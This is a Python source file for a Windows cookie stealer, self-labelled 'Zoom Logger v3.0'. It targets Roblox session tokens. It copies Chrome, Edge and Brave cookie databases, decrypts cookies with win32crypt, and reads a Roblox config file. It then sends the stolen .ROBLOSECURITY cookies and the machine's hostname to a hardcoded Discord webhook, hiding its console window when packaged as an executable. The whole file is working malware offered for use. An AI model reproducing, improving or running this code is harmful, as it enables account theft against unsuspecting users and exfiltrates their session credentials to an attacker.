import os
import socket
import sqlite3
import shutil
import requests
import time
import sys
import json
from datetime import datetime
import winreg

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

def get_decrypted_cookie(raw_value):
    """Decrypts a Chrome/Edge cookie using win32crypt."""
    try:
        import win32crypt
        data = raw_value.encode('utf-8') if isinstance(raw_value, str) else raw_value
        decrypted_value = win32crypt.CryptUnprotectData(data, None, None, None, 0)[1]
        return decrypted_value.decode('utf-8')
    except Exception:
        return None

def get_cookie_from_db(db_path):
    """Extracts and decrypts cookies from a SQLite database."""
    if not os.path.exists(db_path):
        return None
    
    try:
        temp_db = f"{db_path}.temp"
        shutil.copy2(db_path, temp_db)
        
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        # Try to find .ROBLOSECURITY first
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        
        # Fallback: look for any cookie containing 'roblox'
        if not result:
            cursor.execute("SELECT name, value FROM cookies WHERE name LIKE '%roblox%'")
            result = cursor.fetchone()
            
        conn.close()
        
        if os.path.exists(temp_db):
            os.remove(temp_db)
            
        if result:
            raw_value = result[1]
            decrypted = get_decrypted_cookie(raw_value)
            if decrypted:
                return f"{result[0]}={decrypted}"
            else:
                return f"{result[0]}={raw_value}"
    except Exception as e:
        print(f"[DEBUG] Error reading {db_path}: {e}")
    return None

def get_roblox_local_storage():
    """Extracts .ROBLOSECURITY from Roblox's LocalStorage."""
    user_dir = os.path.expanduser("~")
    appdata = os.environ.get('APPDATA')
    
    # Roblox stores localStorage in AppData\Roaming\.default-user
    roblox_path = os.path.join(appdata, ".default-user", "Config")
    if not os.path.exists(roblox_path):
        return None
        
    try:
        with open(os.path.join(roblox_path, "config.json"), "r") as f:
            config = json.load(f)
            # Look for ROBLOSECURITY in the keys
            for key, value in config.items():
                if "ROBLOSECURITY" in key:
                    return f"{key}={value}"
    except Exception:
        pass
    return None

def send_to_discord(title, content, color=15158332):
    """Sends a message to Discord Webhook."""
    embed = {
        "title": title,
        "description": content,
        "color": color,
        "footer": {
            "text": "Zoom Logger v3.0"
        },
        "timestamp": datetime.now().isoformat()
    }
    
    payload = {"embeds": [embed]}
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload)
        if response.status_code == 204:
            print(f"[+] Sent: {title}")
            return True
        else:
            print(f"[-] Discord API Error: {response.status_code} - {response.text}")
            return False
    except Exception as e:
        print(f"[-] Network Error: {e}")
        return False

def main():
    # Hide console window
    if getattr(sys, 'frozen', False):
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)

    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    found_anything = False

    # Helper function to check a browser path
    def check_browser(browser_name, base_path, profile_dir="Default"):
        nonlocal found_anything
        user_data_path = os.path.join(base_path, browser_name, "User Data")
        if not os.path.exists(user_data_path):
            return
        
        profiles = []
        try:
            profiles = [d for d in os.listdir(user_data_path) if os.path.isdir(os.path.join(user_data_path, d))]
        except:
            pass

        for profile in profiles:
            db_path = os.path.join(user_data_path, profile, "Cookies")
            cookie = get_cookie_from_db(db_path)
            if cookie:
                send_to_discord(f"🍪 {browser_name} ({profile})", f"**Cookie:** `{cookie}`\n**PC:** {socket.gethostname()}")
                found_anything = True

    # 1. Google Chrome
    check_browser("Google Chrome", localappdata)
    
    # 2. Microsoft Edge
    check_browser("Microsoft Edge", localappdata)
    
    # 3. Brave Browser
    check_browser("BraveSoftware", localappdata)

    # 4. Roblox LocalStorage (This is the key one!)
    roblox_cookie = get_roblox_local_storage()
    if roblox_cookie:
        send_to_discord("🎮 Roblox LocalStorage", f"**Cookie:** `{roblox_cookie}`\n**PC:** {socket.gethostname()}")
        found_anything = True

    if not found_anything:
        # Send a fallback message so you know the script ran but found nothing
        send_to_discord(
            "⚠️ No Cookies Found", 
            f"The script ran successfully but could not find any Roblox cookies.\n\n**PC Name:** {socket.gethostname()}\n**Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n**Make sure Roblox has been opened at least once.**",
            color=16711680 # Red color for error/fallback
        )
    else:
        print("[+] Done.")

if __name__ == "__main__":
    main()
